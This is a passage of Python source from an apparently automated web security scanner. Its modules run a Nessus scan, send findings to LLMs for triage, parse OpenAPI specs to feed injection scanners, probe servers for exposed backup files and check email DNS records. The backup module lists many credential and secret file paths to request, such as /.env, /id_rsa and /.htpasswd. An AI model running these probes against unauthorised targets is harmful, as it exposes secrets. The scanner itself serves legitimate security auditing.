        _scan_body = {"uuid": "ab4bacd2-05d6-44c3-9ae1-f7582aa8a943",
                      "settings": {"name": f"WS_{domain[:20]}_{int(time.time())}",
                                   "text_targets": _target_ip,
                                   **({"policy_id": _pol_id} if _pol_id else {})}}
        _cr = _s.post(f"{_nurl}/scans", json=_scan_body, timeout=15)
        if _cr.status_code not in (200, 201):
            info(f"Nessus: Scan creation failed — {_cr.status_code}"); _module_done("nessus_scan"); return
        _sid = _cr.json().get("scan", {}).get("id")
        if not _sid:
            info("Nessus: No scan ID returned"); _module_done("nessus_scan"); return
        _s.post(f"{_nurl}/scans/{_sid}/launch", timeout=10)
        info(f"Nessus: Scan {_sid} launched — polling (max 15 min)...")
        _t0 = time.time()
        while time.time() - _t0 < 900:
            time.sleep(30)
            _st = _s.get(f"{_nurl}/scans/{_sid}", timeout=10).json()
            _status = _st.get("info", {}).get("status", "")
            info(f"Nessus: Status = {_status}")
            if _status in ("completed", "canceled", "aborted"):
                _parse_nessus_results(_st, domain); break
        else:
            info("Nessus: Scan still running — check Nessus dashboard for results")
    except Exception as _e:
        info(f"Nessus: {_e}")
    _module_done("nessus_scan")

def _parse_nessus_results(_data, _domain):
    """Parse Nessus scan results and add findings."""
    try:
        _vulns = _data.get("vulnerabilities", [])
        _count = 0
        for _v in _vulns:
            _name    = _v.get("plugin_name", "Nessus Finding")
            _sev_int = _v.get("severity", 0)
            _cnt     = _v.get("count", 1)
            _sev = {4: "Critical", 3: "High", 2: "Medium", 1: "Low"}.get(_sev_int, "Info")
            if _sev_int >= 1:
                add("nessus_scan", {"type": f"Nessus: {_name}", "severity": _sev,
                    "evidence": f"Count: {_cnt} | Severity: {_sev}",
                    "confirmed": _sev_int >= 3})
                _count += 1
        (good if _count == 0 else warn)(f"Nessus: {_count} vulnerabilities found on {_domain}")
    except Exception as _e:
        info(f"Nessus parse error: {_e}")


# ═══ MODULE 90 — LLM AI TRIAGE (v12.0) ══════════════════════════════
def llm_triage_scan():
    """MODULE 90 — AI-assisted false-positive triage via multi-provider LLM.
    Reads all FINDINGS, sends batches to LLM, annotates with ai_verdict/ai_confidence/ai_reasoning.
    Providers auto-detected from env vars. Gracefully skips if no key set."""
    section("MODULE 90 — LLM AI TRIAGE","🤖")

    # --- Provider detection (priority order) ---
    _openai_key    = os.environ.get("OPENAI_API_KEY","").strip()
    _anthropic_key = os.environ.get("ANTHROPIC_API_KEY","").strip()
    _google_key    = os.environ.get("GOOGLE_API_KEY","").strip()
    _groq_key      = os.environ.get("GROQ_API_KEY","").strip()
    _ollama_host   = os.environ.get("OLLAMA_HOST","").strip()       # e.g. http://localhost:11434
    _ollama_model  = os.environ.get("OLLAMA_MODEL","llama3").strip()

    _provider = None
    if _anthropic_key:  _provider = "anthropic"
    elif _openai_key:   _provider = "openai"
    elif _google_key:   _provider = "google"
    elif _groq_key:     _provider = "groq"
    elif _ollama_host:  _provider = "ollama"

    if not _provider:
        info("LLM Triage: No API key set — skipping (set ANTHROPIC_API_KEY, OPENAI_API_KEY, GOOGLE_API_KEY, GROQ_API_KEY, or OLLAMA_HOST)")
        return

    # --- Collect findings ---
    _all_findings = []
    for _cat, _items in FINDINGS.items():
        for _item in _items:
            _all_findings.append({"category": _cat, **_item})

    if not _all_findings:
        info("LLM Triage: No findings to triage")
        return

    good(f"LLM Triage: {len(_all_findings)} finding(s) → provider: {_provider}")

    # --- Build prompt for a single finding ---
    def _build_prompt(finding):
        return (
            "You are a senior penetration tester performing security finding triage.\n"
            "Analyze this vulnerability finding and determine if it is a true positive or false positive.\n\n"
            f"Finding:\n"
            f"  Category: {finding.get('category','unknown')}\n"
            f"  Title: {finding.get('title', finding.get('type',''))}\n"
            f"  Severity: {finding.get('severity','?')}\n"
            f"  Description: {str(finding.get('description',''))[:300]}\n"
            f"  Evidence: {str(finding.get('evidence',''))[:300]}\n"
            f"  Payload: {str(finding.get('payload',''))[:100]}\n"
            f"  Confirmed: {finding.get('confirmed', False)}\n\n"
            "Respond ONLY with a JSON object (no markdown, no explanation outside JSON):\n"
            '{"verdict":"True Positive|False Positive|Needs Manual Verification",'
            '"confidence":"High|Medium|Low",'
            '"reasoning":"<1-2 sentences explaining why>",'
            '"exploitability":"High|Medium|Low|None",'
            '"priority":1-10}'
        )

    # --- Call each provider ---
    def _call_anthropic(prompt):
        import urllib.request as _ur, urllib.error as _ue
        _body = json.dumps({
            "model": "claude-3-haiku-20240307",
            "max_tokens": 300,
            "messages": [{"role": "user", "content": prompt}]
        }).encode()
        _req = _ur.Request(
            "https://api.anthropic.com/v1/messages",
            data=_body,
            headers={"x-api-key": _anthropic_key, "anthropic-version": "2023-06-01",
                     "content-type": "application/json"})
        with _ur.urlopen(_req, timeout=20) as _r:
            _d = json.loads(_r.read())
            return _d["content"][0]["text"]

    def _call_openai(prompt):
        import urllib.request as _ur
        _body = json.dumps({
            "model": "gpt-4o-mini",
            "max_tokens": 300,
            "messages": [{"role": "user", "content": prompt}]
        }).encode()
        _req = _ur.Request(
            "https://api.openai.com/v1/chat/completions",
            data=_body,
            headers={"Authorization": f"Bearer {_openai_key}",
                     "Content-Type": "application/json"})
        with _ur.urlopen(_req, timeout=20) as _r:
            _d = json.loads(_r.read())
            return _d["choices"][0]["message"]["content"]

    def _call_google(prompt):
        import urllib.request as _ur
        _url = f"https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash:generateContent?key={_google_key}"
        _body = json.dumps({"contents": [{"parts": [{"text": prompt}]}]}).encode()
        _req = _ur.Request(_url, data=_body,
                           headers={"Content-Type": "application/json"})
        with _ur.urlopen(_req, timeout=20) as _r:
            _d = json.loads(_r.read())
            return _d["candidates"][0]["content"]["parts"][0]["text"]

    def _call_groq(prompt):
        import urllib.request as _ur
        _body = json.dumps({
            "model": "llama3-8b-8192",
            "max_tokens": 300,
            "messages": [{"role": "user", "content": prompt}]
        }).encode()
        _req = _ur.Request(
            "https://api.groq.com/openai/v1/chat/completions",
            data=_body,
            headers={"Authorization": f"Bearer {_groq_key}",
                     "Content-Type": "application/json"})
        with _ur.urlopen(_req, timeout=20) as _r:
            _d = json.loads(_r.read())
            return _d["choices"][0]["message"]["content"]

    def _call_ollama(prompt):
        import urllib.request as _ur
        _base = _ollama_host.rstrip("/")
        _body = json.dumps({
            "model": _ollama_model, "prompt": prompt, "stream": False
        }).encode()
        _req = _ur.Request(f"{_base}/api/generate", data=_body,
                           headers={"Content-Type": "application/json"})
        with _ur.urlopen(_req, timeout=60) as _r:
            _d = json.loads(_r.read())
            return _d.get("response","")

    _CALLERS = {
        "anthropic": _call_anthropic,
        "openai":    _call_openai,
        "google":    _call_google,
        "groq":      _call_groq,
        "ollama":    _call_ollama,
    }
    _caller = _CALLERS[_provider]

    # --- Triage each finding ---
    _triaged = 0
    _fp_count = 0
    _tp_count = 0
    for _finding in _all_findings[:30]:   # cap at 30 to avoid excessive API cost
        try:
            _prompt   = _build_prompt(_finding)
            _response = _caller(_prompt)
            # Extract JSON from response (handle markdown code fences)
            _json_str = _response.strip()
            if "```" in _json_str:
                _json_str = _json_str.split("```")[1]
                if _json_str.startswith("json"): _json_str = _json_str[4:]
            _result = json.loads(_json_str.strip())

            # Annotate the finding in-place
            _cat = _finding.get("category","")
            _title = _finding.get("title", _finding.get("type",""))
            for _stored in FINDINGS.get(_cat, []):
                if _stored.get("title","") == _title or _stored.get("type","") == _title:
                    _stored["ai_verdict"]       = _result.get("verdict","?")
                    _stored["ai_confidence"]    = _result.get("confidence","?")
                    _stored["ai_reasoning"]     = _result.get("reasoning","")
                    _stored["ai_exploitability"]= _result.get("exploitability","?")
                    _stored["ai_priority"]      = _result.get("priority", 5)
                    _stored["ai_provider"]      = _provider
                    break

            _verdict = _result.get("verdict","?")
            _conf    = _result.get("confidence","?")
            if "False" in _verdict:
                _fp_count += 1
                info(f"  [AI FP] {_finding.get('category','')} — {_title[:60]} (confidence: {_conf})")
            else:
                _tp_count += 1
                _pri = _result.get("priority", 5)
                _msg = f"  [AI TP] {_finding.get('category','')} — {_title[:60]} (priority: {_pri}/10)"
                (vuln if _pri >= 8 else warn if _pri >= 5 else info)(_msg)

            _triaged += 1
        except Exception as _e:
            info(f"LLM Triage error for '{_finding.get('category','')}': {_e}")

    good(f"LLM Triage complete: {_triaged} triaged | {_tp_count} True Positive | {_fp_count} False Positive | provider: {_provider}")
    add("llm_triage", {
        "provider": _provider,
        "triaged": _triaged,
        "true_positives": _tp_count,
        "false_positives": _fp_count,
        "severity": "Info",
        "title": f"AI LLM Triage Complete ({_provider})",
        "description": f"AI triage processed {_triaged} findings: {_tp_count} true positives, {_fp_count} likely false positives. Provider: {_provider}.",
        "recommendation": "Review AI-flagged false positives manually before including in final report.",
        "evidence": f"Triaged {_triaged}/{len(_all_findings)} findings via {_provider}"})


# ═══ MODULE 91 — OPENAPI/SWAGGER INGESTION (v12.0) ═══════════════════
def openapi_ingest(spec_source, base_url):
    """MODULE 91 — Parse OpenAPI 3.x / Swagger 2.0 spec (URL or file path).
    Extracts all endpoints, parameters, and auth schemes.
    Populates OPENAPI_ENDPOINTS global for use by other scan modules."""
    global OPENAPI_ENDPOINTS
    section("MODULE 91 — OPENAPI/SWAGGER ENDPOINT DISCOVERY","📋")

    # --- Load spec (URL or file) ---
    _spec_text = None
    if spec_source.startswith("http://") or spec_source.startswith("https://"):
        try:
            _sr = rget(spec_source, timeout=15)
            _spec_text = _sr.text
            good(f"OpenAPI spec loaded from URL: {spec_source} ({len(_spec_text)} bytes)")
        except Exception as _e:
            warn(f"OpenAPI: Cannot fetch spec from {spec_source}: {_e}"); return
    else:
        try:
            with open(spec_source, "r", encoding="utf-8") as _f:
                _spec_text = _f.read()
            good(f"OpenAPI spec loaded from file: {spec_source} ({len(_spec_text)} bytes)")
        except Exception as _e:
            warn(f"OpenAPI: Cannot read file {spec_source}: {_e}"); return

    # --- Parse JSON or YAML ---
    _spec = None
    try:
        _spec = json.loads(_spec_text)
    except Exception:
        try:
            import yaml as _yaml
            _spec = _yaml.safe_load(_spec_text)
        except ImportError:
            # Manual YAML fallback: try to parse as JSON after basic cleanup
            try:
                import re as _re_y
                # Very basic YAML→JSON for simple specs
                _lines = []
                for _l in _spec_text.splitlines():
                    _l2 = _re_y.sub(r'^(\s*)(\w[\w-]*):', r'\1"\2":', _l)
                    _lines.append(_l2)
                _spec = json.loads("{" + "\n".join(_lines) + "}")
            except Exception:
                warn("OpenAPI: Could not parse spec as JSON or YAML. Install PyYAML: pip3 install pyyaml"); return
        except Exception as _e:
            warn(f"OpenAPI: Parse error: {_e}"); return

    if not _spec:
        warn("OpenAPI: Empty spec"); return

    # --- Detect format version ---
    _version = str(_spec.get("openapi","") or _spec.get("swagger",""))
    info(f"OpenAPI spec version: {_version or 'unknown'}")

    # --- Determine base URL from spec or fallback to scan target ---
    _spec_base = base_url.rstrip("/")
    if "servers" in _spec and _spec["servers"]:
        _srv_url = _spec["servers"][0].get("url","")
        if _srv_url.startswith("http"):
            _spec_base = _srv_url.rstrip("/")
    elif "host" in _spec:
        _scheme = _spec.get("schemes",["https"])[0]
        _base_path = _spec.get("basePath","/").rstrip("/")
        _spec_base = f"{_scheme}://{_spec['host']}{_base_path}"
    info(f"API base URL: {_spec_base}")

    # --- Extract paths & operations ---
    _paths = _spec.get("paths", {})
    _endpoints = []
    _auth_schemes = list(_spec.get("securityDefinitions", {}).keys()) + \
                    list((_spec.get("components",{}) or {}).get("securitySchemes",{}).keys())
    if _auth_schemes:
        info(f"Auth schemes detected: {', '.join(_auth_schemes)}")

    for _path, _path_item in _paths.items():
        if not isinstance(_path_item, dict): continue
        for _method in ["get","post","put","patch","delete","options","head"]:
            _op = _path_item.get(_method)
            if not isinstance(_op, dict): continue

            # Collect parameters
            _params_all = list(_path_item.get("parameters",[]) or []) + list(_op.get("parameters",[]) or [])
            _query_params = {}
            _path_params  = {}
            _body_fields  = {}

            for _p in _params_all:
                if not isinstance(_p, dict): continue
                _pname = _p.get("name","p")
                _pin   = _p.get("in","")
                _ptype = _p.get("type","string") or \
                         ((_p.get("schema") or {}).get("type","string"))
                _example = _p.get("example") or _p.get("default") or \
                           ("1" if _ptype in ("integer","number") else "test")
                if _pin == "query":
                    _query_params[_pname] = str(_example)
                elif _pin == "path":
                    _path_params[_pname]  = str(_example)
                elif _pin == "header":
                    pass  # skip for now

            # Request body (OpenAPI 3.x)
            _rb = _op.get("requestBody",{}) or {}
            _content = (_rb.get("content",{}) or {})
            for _ct, _ct_data in _content.items():
                _schema = (_ct_data.get("schema",{}) or {})
                _props  = _schema.get("properties",{}) or {}
                for _fn, _fs in _props.items():
                    _ftype   = (_fs.get("type","string") if isinstance(_fs,dict) else "string")
                    _fexample= (_fs.get("example") or _fs.get("default") if isinstance(_fs,dict) else None)
                    _body_fields[_fn] = str(_fexample or ("1" if _ftype in ("integer","number") else "test"))

            # Build test URL
            _test_path = _path
            for _pp, _pv in _path_params.items():
                _test_path = _test_path.replace(f"{{{_pp}}}", _pv)
            _test_url = _spec_base + _test_path
            if _query_params:
                from urllib.parse import urlencode as _ue2
                _test_url += "?" + _ue2(_query_params)

            _ep = {
                "method":        _method.upper(),
                "path":          _path,
                "test_url":      _test_url,
                "query_params":  _query_params,
                "path_params":   _path_params,
                "body_fields":   _body_fields,
                "summary":       _op.get("summary","")[:80],
                "tags":          _op.get("tags",["api"]),
                "auth_required": bool(_op.get("security") or _spec.get("security")),
                "operation_id":  _op.get("operationId",""),
            }
            _endpoints.append(_ep)

    info(f"OpenAPI: {len(_endpoints)} endpoint(s) extracted from {len(_paths)} path(s)")

    # --- IDOR check: paths with {id} or {userId} ---
    _idor_paths = [e for e in _endpoints if any("{" in e["path"] and k in e["path"].lower()
                   for k in ["id","user","account","profile","order","item"])]
    if _idor_paths:
        warn(f"OpenAPI IDOR candidates: {len(_idor_paths)} path(s) with ID parameters")
        for _ep in _idor_paths[:5]:
            add("openapi_scan", {
                "method": _ep["method"], "path": _ep["path"],
                "test_url": _ep["test_url"], "severity": "Medium",
                "title": f"OpenAPI IDOR Candidate: {_ep['method']} {_ep['path']}",
                "description": f"Endpoint '{_ep['method']} {_ep['path']}' takes an ID-like path parameter. Test for IDOR by substituting other users' IDs.",
                "recommendation": "Ensure object-level authorization is enforced for all ID-based endpoints.",
                "evidence": f"Path: {_ep['path']} | Params: {list(_ep['path_params'].keys())}"})

    # --- Unauthenticated endpoints ---
    _unauth = [e for e in _endpoints if not e["auth_required"] and e["method"] in ("POST","PUT","DELETE","PATCH")]
    if _unauth:
        warn(f"OpenAPI: {len(_unauth)} write-method endpoint(s) with no declared auth")
        for _ep in _unauth[:3]:
            add("openapi_scan", {
                "method": _ep["method"], "path": _ep["path"],
                "test_url": _ep["test_url"], "severity": "Medium",
                "title": f"OpenAPI Unauthenticated Write: {_ep['method']} {_ep['path']}",
                "description": f"Endpoint '{_ep['method']} {_ep['path']}' has no declared security requirement. Verify it enforces authentication.",
                "recommendation": "Declare security requirements for all write endpoints in the OpenAPI spec and enforce them server-side.",
                "evidence": f"No 'security' field on operation {_ep['operation_id'] or _ep['path']}"})

    # --- Auth schemes analysis ---
    _spec_components = _spec.get("components",{}) or {}
    _sec_schemes = {**(_spec.get("securityDefinitions",{}) or {}),
                    **(_spec_components.get("securitySchemes",{}) or {})}
    for _sname, _sdef in _sec_schemes.items():
        if not isinstance(_sdef, dict): continue
        _stype = _sdef.get("type","").lower()
        _sin   = _sdef.get("in","").lower()
        if _stype == "apikey" and _sin == "query":
            warn(f"OpenAPI: API key passed in query string ('{_sname}') — risks key leakage in logs/cache")
            add("openapi_scan", {
                "severity": "Medium", "title": f"API Key in Query String: {_sname}",
                "description": "API key transmitted as URL query parameter. Easily captured in server logs, browser history, and intermediate caches.",
                "recommendation": "Move API key to Authorization header or X-API-Key header.",
                "evidence": f"securityScheme '{_sname}': type=apiKey in=query"})
        if _stype == "http" and _sdef.get("scheme","").lower() == "basic":
            warn(f"OpenAPI: HTTP Basic auth used ('{_sname}') — credentials sent base64 unencrypted over HTTP")
            add("openapi_scan", {
                "severity": "Medium", "title": f"HTTP Basic Auth Declared: {_sname}",
                "description": "HTTP Basic Authentication sends credentials as base64-encoded username:password. Without HTTPS it is trivially captured.",
                "recommendation": "Replace Basic Auth with OAuth 2.0 / Bearer tokens.",
                "evidence": f"securityScheme '{_sname}': type=http scheme=basic"})

    # --- Store endpoints globally for other modules ---
    OPENAPI_ENDPOINTS.extend(_endpoints)

    # --- Print summary table ---
    info(f"\n{'Method':<8} {'Auth':<5} {'Path'}")
    info(f"{'-'*8} {'-'*5} {'-'*50}")
    for _ep in _endpoints[:20]:
        _a = "✓" if _ep["auth_required"] else "✗"
        info(f"  {_ep['method']:<6} {_a:<5} {_ep['path']}")
    if len(_endpoints) > 20:
        info(f"  ... and {len(_endpoints)-20} more endpoints")

    good(f"OpenAPI ingestion complete: {len(_endpoints)} endpoints ready for injection into scan modules")
    add("openapi_scan", {
        "severity": "Info",
        "title": f"OpenAPI Spec Parsed: {len(_endpoints)} Endpoints",
        "description": f"Spec version {_version} parsed successfully. {len(_endpoints)} endpoints extracted. Auth schemes: {', '.join(_auth_schemes) or 'none declared'}.",
        "recommendation": "Review all extracted endpoints for missing auth, excessive permissions, and sensitive data exposure.",
        "evidence": f"Source: {spec_source} | Paths: {len(_paths)} | Endpoints: {len(_endpoints)} | Auth schemes: {_auth_schemes}"})


def _openapi_inject_sqli(url):
    """Inject OpenAPI-discovered endpoints into SQLi scanner."""
    if not OPENAPI_ENDPOINTS:
        return
    info(f"SQLi → injecting {min(len(OPENAPI_ENDPOINTS),15)} OpenAPI endpoint(s)...")
    for _ep in OPENAPI_ENDPOINTS[:15]:
        if _ep["query_params"] or _ep["body_fields"]:
            try:
                sqli_scan(_ep["test_url"])
            except Exception:
                pass


def _openapi_inject_xss(url):
    """Inject OpenAPI-discovered endpoints into XSS scanner."""
    if not OPENAPI_ENDPOINTS:
        return
    info(f"XSS → injecting {min(len(OPENAPI_ENDPOINTS),15)} OpenAPI endpoint(s)...")
    for _ep in OPENAPI_ENDPOINTS[:15]:
        if _ep["query_params"]:
            try:
                xss_scan(_ep["test_url"])
            except Exception:
                pass


def _openapi_inject_idor(url):
    """Inject OpenAPI IDOR candidates into IDOR scanner."""
    if not OPENAPI_ENDPOINTS:
        return
    _idor_eps = [e for e in OPENAPI_ENDPOINTS if any("{" in e["path"] for _ in [1])]
    info(f"IDOR → injecting {min(len(_idor_eps),10)} OpenAPI path-param endpoint(s)...")
    for _ep in _idor_eps[:10]:
        try:
            idor_scan(_ep["test_url"], skip_idor=False)
        except Exception:
            pass


# ═══ MODULE 87 — HTTP REQUEST SMUGGLING (v12.0) ══════════════════════
def backup_file_scan(url):
    """MODULE 88 — Discover backup, temp, config and sensitive files left on server."""
    if _module_skip("backup_files"): info("Skipping Backup File Discovery (already done)"); return
    section("MODULE 88 — BACKUP & SENSITIVE FILE DISCOVERY","🗄️")

    parsed   = urlparse(url)
    base     = f"{parsed.scheme}://{parsed.netloc}"
    base_path = parsed.path.rstrip("/") or ""

    # Derive filename variants from URL path
    _path_parts = [p for p in base_path.split("/") if p]
    _base_names  = []
    if _path_parts:
        _last = _path_parts[-1]
        # Strip extension if present
        if "." in _last:
            _base_names.append(_last.rsplit(".",1)[0])
        _base_names.append(_last)
    _base_names += ["index","config","app","web","database","db","settings","admin",
                    "backup","data","api","main","site","server"]

    # Extensions to try for each base name
    BACKUP_EXT = [
        ".bak",".bak1",".bak2",".backup",".old",".old1",".orig",".original",
        ".save",".saved",".copy",".tmp",".temp",".swp",".swo",".1",".2",
        ".zip",".tar",".tar.gz",".tgz",".tar.bz2",".gz",
        ".sql",".sql.gz",".db",".sqlite",".sqlite3",
        "~","._bak","(1)","(copy)","_backup","_old","_bkp",
    ]

    # Static sensitive paths always tested (no extension variants)
    SENSITIVE_PATHS = [
        "/.env", "/.env.local", "/.env.production", "/.env.backup",
        "/.env.bak", "/.env.old", "/.env.example",
        "/.git/config", "/.git/HEAD", "/.git/COMMIT_EDITMSG",
        "/.svn/entries", "/.hg/hgrc",
        "/.DS_Store", "/Thumbs.db", "/desktop.ini",
        "/composer.json", "/composer.lock", "/package.json", "/package-lock.json",
        "/yarn.lock", "/Pipfile", "/Pipfile.lock", "/requirements.txt",
        "/Gemfile", "/Gemfile.lock",
        "/web.config", "/web.config.bak",
        "/.htaccess", "/.htaccess.bak", "/.htpasswd",
        "/phpinfo.php", "/info.php", "/test.php", "/debug.php",
        "/config.php", "/config.php.bak", "/configuration.php",
        "/wp-config.php", "/wp-config.php.bak",
        "/config.yml", "/config.yaml", "/config.json", "/settings.json",
        "/application.properties", "/application.yml",
        "/secrets.json", "/credentials.json", "/key.json", "/keys.json",
        "/id_rsa", "/id_rsa.pub", "/id_dsa",
        "/robots.txt", "/sitemap.xml", "/.well-known/security.txt",
        "/server-status", "/server-info", "/_profiler",
        "/adminer.php", "/phpmyadmin/", "/pma/", "/mysql/",
        "/.bash_history", "/.bash_rc", "/.profile",
        "/dump.sql", "/backup.sql", "/db.sql", "/database.sql",
        "/backup.zip", "/site.zip", "/www.zip", "/backup.tar.gz",
        "/error_log", "/error.log", "/access_log", "/access.log",
        "/logs/error.log", "/logs/access.log", "/log/error.log",
        "/logs/", "/log/", "/debug/", "/trace/",
    ]

    _found_backups = []

    def _check(path):
        try:
            full = base + path
            r = rget(full, timeout=8, allow_redirects=False)
            # Only flag 200 OK responses with meaningful content (not empty 200s)
            if r.status_code == 200 and len(r.text) > 50:
                ct = r.headers.get("Content-Type","").lower()
                # Skip if it's clearly HTML (may be a catch-all 200 page)
                _low = r.text[:500].lower()
                _is_html_page = "<!doctype" in _low or "<html" in _low
                # Backup/binary files and plaintext config files should NOT be HTML
                _is_binary_ext = any(path.endswith(e) for e in [".zip",".tar",".tar.gz",".tgz",".gz",".sql",".db",".sqlite",".sqlite3"])
                _is_code = any(path.endswith(e) for e in [".php",".py",".rb",".js",".json",".yml",".yaml",".xml",".properties",".env",".bak",".old",".sql",".config",".conf"])
                _is_text_config = any(x in _low for x in ["password","secret","token","apikey","api_key","database","db_pass","db_name","key =","key=","pwd","username","user =","host =","port ="])
                # If response is HTML, it's a soft-404 false positive for binary/backup files
                if _is_html_page and not _is_text_config:
                    return None
                if (_is_binary_ext and not _is_html_page) or (_is_code and not _is_html_page) or _is_text_config:
                    severity = "Critical" if any(x in _low for x in ["password","secret","token","apikey","api_key","db_pass","private_key","aws_secret"]) else "High"
                    return (path, r.status_code, len(r.text), severity)
                elif not _is_html_page:
                    return (path, r.status_code, len(r.text), "Medium")
            return None
        except Exception:
            return None

    # Build all paths to test
    _all_paths = list(SENSITIVE_PATHS)
    for _bn in _base_names[:5]:
        for _ext in BACKUP_EXT:
            _all_paths.append(f"{base_path}/{_bn}{_ext}")
            _all_paths.append(f"/{_bn}{_ext}")

    info(f"Backup scan: testing {len(_all_paths)} paths...")
    with ThreadPoolExecutor(max_workers=15) as ex:
        futs = {ex.submit(_check, p): p for p in _all_paths}
        for f in as_completed(futs):
            try:
                res = f.result()
                if res:
                    _path, _code, _size, _sev = res
                    _found_backups.append((_path, _sev))
                    vuln(f"Backup/Sensitive file FOUND: {_path} [{_code}] {_size}B", _sev)
                    add("backup_files", {
                        "path": _path,
                        "url": base + _path,
                        "size_bytes": _size,
                        "confirmed": True,
                        "severity": _sev,
                        "title": f"Sensitive/Backup File Exposed: {_path}",
                        "description": f"File '{_path}' returned HTTP 200 with {_size} bytes of content. May contain credentials, source code, database dumps, or configuration secrets.",
                        "recommendation": "Remove backup and temporary files from the web root. Add rules to .htaccess/nginx to deny access to .bak/.env/.sql files. Rotate any exposed credentials immediately.",
                        "evidence": f"HTTP 200 at {base+_path} | Content-length: {_size}B"})
            except Exception:
                pass

    if not _found_backups:
        good("No accessible backup or sensitive files found")
    else:
        warn(f"Backup/Sensitive file scan: {len(_found_backups)} file(s) exposed!")
    _module_done("backup_files")


# ═══ MODULE 89 — EMAIL SECURITY (SPF / DKIM / DMARC) (v12.0) ════════
def email_security_scan(url, domain):
    """MODULE 89 — Check SPF, DKIM, and DMARC DNS records for email spoofing risk."""
    if _module_skip("email_security"): info("Skipping Email Security (already done)"); return
    section("MODULE 89 — EMAIL SECURITY (SPF / DKIM / DMARC)","📧")
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — no email domain to check, skipping")
        _module_done("email_security"); return

    try:
        import dns.resolver as _dns_res
    except ImportError:
        try:
            import subprocess as _sp
            _dns_res = None
        except Exception:
            info("Email security: dnspython not installed — using nslookup fallback")
            _dns_res = None

    def _dns_txt(name):
        """Return list of TXT record strings for a DNS name."""
        if _dns_res:
            try:
                answers = _dns_res.resolve(name, "TXT")
                return [b"".join(r.strings).decode("utf-8", errors="replace") for r in answers]
            except Exception:
                return []
        else:
            # Fallback: use subprocess nslookup / dig
            import subprocess as _sp2
            try:
                _out = _sp2.run(["dig", "+short", "TXT", name], capture_output=True, text=True, timeout=10)
                if _out.returncode == 0:
                    _lines = [l.strip().strip('"') for l in _out.stdout.splitlines() if l.strip()]
                    return _lines
            except Exception:
                pass
            return []

    # --- SPF ---
    info(f"Checking SPF record for {domain}...")
    _spf_records = [r for r in _dns_txt(domain) if r.lower().startswith("v=spf1")]
    if not _spf_records:
        vuln(f"SPF record MISSING for {domain}", "High")
        add("email_security", {
            "check": "SPF", "domain": domain, "severity": "High",
            "title": f"SPF Record Missing — {domain} Is Spoofable",
            "description": f"No SPF TXT record found for {domain}. Without SPF, anyone can send email claiming to be from @{domain}, enabling phishing and BEC attacks.",
            "recommendation": "Add an SPF record to your DNS: 'v=spf1 include:your-mailprovider.com ~all' (use -all for hard fail). Keep it under 10 DNS lookups.",
            "evidence": f"No 'v=spf1' TXT record found at {domain}"})
    else:
        _spf = _spf_records[0]
        good(f"SPF record found: {_spf[:120]}")
        # Check for weak SPF ending
        if _spf.strip().endswith("+all"):
            vuln(f"SPF uses '+all' (PASS all) — anyone can send as {domain}!", "Critical")
            add("email_security", {
                "check": "SPF_all_plus", "domain": domain, "severity": "Critical",
                "title": f"SPF +all — All Servers Permitted to Send as {domain}",
                "description": f"SPF record ends with '+all', authorizing ANY server to send email as @{domain}. This is equivalent to no SPF.",
                "recommendation": "Change '+all' to '-all' (hard fail) or '~all' (soft fail).",
                "evidence": f"SPF record: {_spf[:200]}"})
        elif _spf.strip().endswith("?all"):
            warn(f"SPF uses '?all' (neutral) — provides no protection for {domain}")
            add("email_security", {
                "check": "SPF_all_neutral", "domain": domain, "severity": "Medium",
                "title": f"SPF ?all — Neutral Policy Provides No Spoofing Protection",
                "description": "SPF ?all means servers not listed are neither permitted nor blocked. Provides no protection against email spoofing.",
                "recommendation": "Change '?all' to '~all' or '-all'.",
                "evidence": f"SPF record: {_spf[:200]}"})
        elif "~all" in _spf:
            info(f"SPF uses '~all' (soft fail) — consider upgrading to '-all' for stricter enforcement")
        elif "-all" in _spf:
            good(f"SPF uses '-all' (hard fail) — good policy")

    # --- DKIM (check common selectors) ---
    info(f"Checking DKIM records for {domain} (common selectors)...")
    DKIM_SELECTORS = [
        "default","google","mail","dkim","email","smtp","selector1","selector2",
        "k1","k2","s1","s2","mx","mta","postfix","sendgrid","mailgun","mandrill",
        "amazonses","sparkpost","mailchimp","zoho","protonmail","office365","m1",
    ]
    _dkim_found = []
    for _sel in DKIM_SELECTORS:
        _dkim_name = f"{_sel}._domainkey.{domain}"
        _dkim_recs = _dns_txt(_dkim_name)
        for _rec in _dkim_recs:
            if "v=dkim1" in _rec.lower() or "p=" in _rec.lower():
                _dkim_found.append((_sel, _rec))
                good(f"DKIM selector '{_sel}' found: {_rec[:100]}...")
                # Check for weak/empty key
                if "p=;" in _rec or "p= " in _rec.replace("p=;",""):
                    vuln(f"DKIM selector '{_sel}' has EMPTY public key (key revoked/broken)", "High")
                    add("email_security", {
                        "check": "DKIM_empty_key", "domain": domain, "selector": _sel, "severity": "High",
                        "title": f"DKIM Selector '{_sel}' Has Empty Public Key",
                        "description": "An empty 'p=' field means the DKIM key is revoked. Mail signed with this selector will fail DKIM verification, breaking email delivery.",
                        "recommendation": "Remove the DNS record or replace with a valid DKIM key.",
                        "evidence": f"DKIM record at {_dkim_name}: {_rec[:200]}"})
                break

    if not _dkim_found:
        warn(f"No DKIM records found for {domain} (tested {len(DKIM_SELECTORS)} common selectors)")
        add("email_security", {
            "check": "DKIM_missing", "domain": domain, "severity": "Medium",
            "title": f"DKIM Not Configured — {domain}",
            "description": f"No DKIM TXT records found for common selectors at {domain}. Without DKIM, email integrity cannot be verified and messages may be altered in transit.",
            "recommendation": "Configure DKIM with your email provider and publish the public key TXT record under SELECTOR._domainkey.yourdomain.com.",
            "evidence": f"No 'v=DKIM1' records at any tested selector for {domain}"})
    else:
        good(f"DKIM: {len(_dkim_found)} selector(s) found")

    # --- DMARC ---
    info(f"Checking DMARC record for _dmarc.{domain}...")
    _dmarc_records = [r for r in _dns_txt(f"_dmarc.{domain}") if "v=dmarc1" in r.lower()]
    if not _dmarc_records:
        vuln(f"DMARC record MISSING for {domain}", "High")
        add("email_security", {
            "check": "DMARC_missing", "domain": domain, "severity": "High",
            "title": f"DMARC Record Missing — {domain}",
            "description": f"No DMARC record at _dmarc.{domain}. Without DMARC, there is no policy telling receiving servers what to do with unauthenticated emails — phishing is easy.",
            "recommendation": "Add DMARC record: '_dmarc.yourdomain.com TXT \"v=DMARC1; p=quarantine; rua=mailto:dmarc@yourdomain.com\"'. Start with p=none for monitoring, then upgrade to quarantine/reject.",
            "evidence": f"No 'v=DMARC1' TXT record at _dmarc.{domain}"})
    else:
        _dmarc = _dmarc_records[0]
        good(f"DMARC record found: {_dmarc[:150]}")
        # Parse policy
